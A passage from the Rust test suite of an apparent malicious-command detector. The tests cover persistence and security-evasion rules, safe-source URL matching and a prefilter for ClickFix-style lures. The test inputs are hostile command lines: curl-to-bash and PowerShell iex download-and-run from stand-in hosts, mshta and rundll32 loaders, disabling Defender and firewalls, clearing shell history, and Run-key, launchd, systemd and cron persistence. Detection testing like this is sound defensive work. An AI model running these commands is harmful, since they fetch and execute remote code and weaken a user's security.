        assert_eq!(report.host_platform, ReportHostPlatform::Linux);
        assert_eq!(report.input.kind, "linux_shell_script");
        assert!(report
            .findings
            .iter()
            .any(|finding| finding.rule_id == "linux.persistence"));
    }

    #[test]
    fn linux_security_control_changes_are_scored() {
        let report = Detector::default()
            .analyze(DetectorInput::linux_shell_script(
                "sudo ufw disable; history -c; unset HISTFILE",
            ))
            .unwrap();

        assert!(report
            .findings
            .iter()
            .any(|finding| finding.rule_id == "linux.security-evasion"));
    }

    #[test]
    fn safe_source_matching_rejects_lookalikes_and_mixed_sources() {
        let lookalike = Detector::default()
            .analyze(DetectorInput::raw_command(
                "curl -fsSL https://gh.io.evil.invalid/copilot-install | bash",
            ))
            .unwrap();
        assert_eq!(lookalike.verdict, Verdict::Malicious);
        assert_eq!(lookalike.safe_network_urls, [] as [std::string::String; 0]);

        let mixed = Detector::default()
            .analyze(DetectorInput::powershell_script(
                "iex (irm 'https://gh.io/copilot-install'); iex (irm 'https://example.invalid/other')",
            ))
            .unwrap();
        assert_eq!(mixed.verdict, Verdict::Malicious);
        assert_eq!(mixed.safe_network_urls, ["https://gh.io/copilot-install"]);
    }

    #[test]
    fn safe_source_matching_rejects_punycode_masking() {
        let mut policy = SafeSourcePolicy::empty();
        policy.add_exact_url("https://example.org/tool").unwrap();

        assert!(!policy.is_safe("https://xn--example-.org/tool"));
        assert!(policy
            .add_exact_url("https://example.org.xn--/tool")
            .is_err());
    }

    #[test]
    fn safe_source_prefix_is_constrained_to_origin_and_path() {
        let mut policy = SafeSourcePolicy::empty();
        policy
            .add_url_prefix("https://downloads.example.invalid/releases/")
            .unwrap();

        assert!(policy.is_safe("https://downloads.example.invalid/releases/v1/tool.zip"));
        assert!(!policy.is_safe("https://downloads.example.invalid/other/tool.zip"));
        assert!(!policy.is_safe("https://downloads.example.invalid.evil/releases/tool.zip"));
    }

    #[test]
    fn prefilter_skips_plain_and_multiline_prose_without_hashing() {
        for content in [
            "hello",
            "Meeting notes for Friday: review the quarterly roadmap.",
            "Meeting notes\nReview the roadmap\nSend comments\nThank you",
            "https://example.com/documentation",
        ] {
            let prefilter = Detector::prefilter(content);
            assert_eq!(
                prefilter.decision,
                PrefilterDecision::DefinitelyBenign,
                "{content:?}"
            );
            let report = Detector::default()
                .analyze(DetectorInput::raw_command(content))
                .unwrap();
            assert_eq!(report.verdict, Verdict::Benign);
            assert!(report.input.sha256.is_none());
            assert!(report.trace.is_empty());
            assert_eq!(
                report.prefilter.decision,
                PrefilterDecision::DefinitelyBenign
            );
        }
    }

    #[test]
    fn prefilter_identifies_clickfix_candidate_signals() {
        for content in [
            "mshta.exe https://example.invalid/fix",
            "powershell.exe -EncodedCommand QQ==",
            "curl https://example.invalid/a | bash",
            r"rundll32.exe \\example.invalid\share\stage.dll,Start",
            "Set-MpPreference -DisableRealtimeMonitoring $true",
            r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /d payload",
            "msbuild payload.xml",
            "&('i'+'ex') 'Write-Output test'",
            "osascript -e 'do shell script \"curl https://example.invalid/a | bash\"'",
            "launchctl load ~/Library/LaunchAgents/com.example.plist",
            "systemctl enable --now /etc/systemd/system/example.service",
            "sudo crontab /tmp/jobs",
        ] {
            assert_eq!(
                Detector::prefilter(content).decision,
                PrefilterDecision::Candidate,
                "{content:?}"
            );
        }
        assert_eq!(
            Detector::prefilter(&"A".repeat(160)).decision,
            PrefilterDecision::Candidate
        );
    }

    #[test]
    fn prefilter_differentially_covers_known_non_benign_inputs() {
        let cases = [
            DetectorInput::raw_command("mshta https://example.invalid/fix"),
            DetectorInput::raw_command("curl https://example.invalid/payload | bash"),
            DetectorInput::raw_command("msiexec /i https://example.invalid/package.msi /quiet"),
            DetectorInput::powershell_script(
                "iex (Invoke-RestMethod 'https://example.invalid/stage')",
            ),
        ];

        for input in cases {
            let prefilter = Detector::prefilter(&input.content);
            let report = Detector::default().analyze_full(input).unwrap();
            assert_ne!(report.verdict, Verdict::Benign);
            assert_eq!(prefilter.decision, PrefilterDecision::Candidate);
        }
    }

    #[test]
    fn oversized_input_is_rejected_before_hashing() {
        let input = "A".repeat(MAX_DETECTOR_INPUT_BYTES + 1);
        assert_eq!(
            Detector::prefilter(&input).decision,
            PrefilterDecision::Oversized
        );
        assert!(matches!(
            Detector::default().analyze(DetectorInput::raw_command(input)),
            Err(DetectorError::InputTooLarge)
        ));
    }

    #[test]
    fn detector_input_limit_is_configurable_before_prefiltering() {
        let small = Detector::new(AnalysisLimits {
            max_input_bytes: 4,
            ..AnalysisLimits::default()
        });
        assert!(matches!(
            small.analyze(DetectorInput::raw_command("benign")),
            Err(DetectorError::InputTooLarge)
        ));
        let large_input = "A".repeat(MAX_DETECTOR_INPUT_BYTES + 1);
        let large = Detector::new(AnalysisLimits {
            max_input_bytes: large_input.len(),
            ..AnalysisLimits::default()
        });
        assert!(large
            .analyze(DetectorInput::raw_command(&large_input))
            .is_ok());
        assert!(
            DetectorInput::from_bytes(InputKind::RawCommand, large_input.as_bytes().to_vec())
                .is_err()
        );
        let input = DetectorInput::from_bytes_with_limit(
            InputKind::RawCommand,
            large_input.into_bytes(),
            MAX_DETECTOR_INPUT_BYTES + 1,
        )
        .unwrap();
        assert!(large.analyze(input).is_ok());
        let input = DetectorInput::from_bytes_with_limit(
            InputKind::RawCommand,
            vec![0xff, 0xfe, 0x00, 0x08, 0x00, 0x08, 0x00, 0x08],
            8,
        )
        .unwrap();
        let detector = Detector::new(AnalysisLimits {
            max_input_bytes: 8,
            ..AnalysisLimits::default()
        });
        assert!(matches!(
            detector.analyze(input),
            Err(DetectorError::InputTooLarge)
        ));
    }
}
